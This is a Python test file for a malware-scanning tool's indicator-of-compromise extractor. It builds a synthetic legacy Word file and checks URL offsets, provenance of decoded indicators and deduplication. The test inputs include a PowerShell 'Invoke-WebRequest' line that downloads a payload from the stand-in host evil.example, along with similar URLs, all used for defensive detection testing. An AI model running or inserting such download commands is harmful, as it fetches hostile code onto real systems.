from __future__ import annotations

import struct

from malguard.security_intelligence.ioc.extractor import ExtractionSource, IOCExtractor
from tests.conftest import build_legacy_office_cfb


def _entry_offset(raw: bytes, name: str) -> int:
    sector_size = 1 << int.from_bytes(raw[30:32], "little")
    base = (int.from_bytes(raw[48:52], "little") + 1) * sector_size
    for slot in range(sector_size // 128):
        offset = base + slot * 128
        name_len = int.from_bytes(raw[offset + 64 : offset + 66], "little")
        if name_len > 2 and raw[offset : offset + name_len - 2].decode(
            "utf-16-le"
        ) == name:
            return offset
    raise AssertionError(f"no directory entry named {name!r}")


def _cfb_with_word_body(body: bytes) -> bytes:
    """A synthetic CFB whose WordDocument stream really holds ``body``."""
    raw = bytearray(build_legacy_office_cfb((("WordDocument", 2),)))
    sector_size = 1 << int.from_bytes(raw[30:32], "little")
    entry = _entry_offset(raw, "WordDocument")
    stream_id = len(raw) // sector_size - 1
    fat_sector = int.from_bytes(raw[76:80], "little")
    struct.pack_into(
        "<I", raw, (fat_sector + 1) * sector_size + 4 * stream_id, 0xFFFFFFFE
    )
    struct.pack_into("<I", raw, entry + 116, stream_id)
    struct.pack_into("<I", raw, entry + 120, len(body))
    return bytes(raw) + body.ljust(sector_size, b"\x00")


def test_cfb_ioc_offset_names_the_stream_it_lands_in() -> None:
    body = b"\x00" * 16 + b"http://evil.example/x" + b"\x00" * 16
    data = _cfb_with_word_body(body)
    source = ExtractionSource(
        analyzer="file_scanner", file_path="sample.doc", file_sha256="a" * 64
    )

    iocs = IOCExtractor().extract_from_bytes(data, source)

    url = next(ioc for ioc in iocs if ioc.indicator_type == "url")
    assert url.file_offset is not None
    assert url.file_region == "worddocument +0x10"


def test_decoded_ioc_has_provenance():
    extractor = IOCExtractor()
    source = ExtractionSource(analyzer="file_scanner", file_path="sample.ps1", file_sha256="a" * 64)
    iocs = extractor.extract_from_text(
        "Invoke-WebRequest http://evil.example/payload",
        source,
        content_origin="decoded",
        decoding_depth=2,
        decoding_technique="powershell_encoded_command",
        transformation_sequence=["powershell_encoded_command"],
        source_location="sample.ps1",
    )
    assert iocs
    ioc = iocs[0]
    assert ioc.content_origin == "decoded"
    assert ioc.decoding_depth == 2
    assert ioc.decoding_technique == "powershell_encoded_command"
    assert "decoded" in ioc.tags


def test_original_and_decoded_iocs_not_deduped_together():
    extractor = IOCExtractor()
    source = ExtractionSource(analyzer="file_scanner", file_path="sample.ps1", file_sha256="a" * 64)
    original = extractor.extract_from_text("http://evil.example/a", source, content_origin="original")
    decoded = extractor.extract_from_text("http://evil.example/a", source, content_origin="decoded")
    # deduplicate_iocs includes origin in key; combining should keep both
    from malguard.security_intelligence.ioc.normalizer import deduplicate_iocs

    combined = deduplicate_iocs(original + decoded)
    origins = {i.content_origin for i in combined}
    assert origins == {"original", "decoded"}
